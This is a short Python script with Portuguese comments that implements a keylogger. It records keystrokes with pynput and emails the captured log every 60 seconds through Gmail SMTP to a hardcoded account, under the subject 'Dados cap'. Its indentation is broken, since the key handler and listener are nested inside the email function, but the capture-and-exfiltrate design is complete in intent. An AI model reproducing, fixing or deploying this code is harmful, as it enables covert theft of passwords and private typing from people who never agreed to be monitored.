from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

#Configurações do email
EMAIL_ORIGEM = "loggerpsy31@gmail.com"
EMAIL_DESTINO ="loggerpsy31@gmail.com"
SENHA_EMAIL = "00000000"

log = ""
def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = 'Dados cap'
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL) 
            server.sendmail(EMAIL_ORIGEM, EMAIL_DESTINO, msg.as_string())
            server.quit()

        except Exception as e:
            print(f"Erro ao enviar email: {e}")

    log = ""

    #Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()    

    def on_press(key):
        global log
        try:
            #se for uma tecla normal 
            log += key.char

        except AttributeError:
            #se for uma tecla especial
            if key == keyboard.Key.space:
                log += " "
            elif key == keyboard.Key.enter:
                log += "\n"
            elif key == keyboard.Key.tab:
                log += "\n"
            elif key == keyboard.Key.backspace:
                log += "[<] "
            elif key == keyboard.Key.esc:
                log += " [ESC] "
            else: 
                pass #Ignorar control, shift, etc..
           

        #Inicia o keylogger e o envio automatico

        with keyboard.Listener(on_press=on_press) as listener:
            enviar_email()
            listener.join() 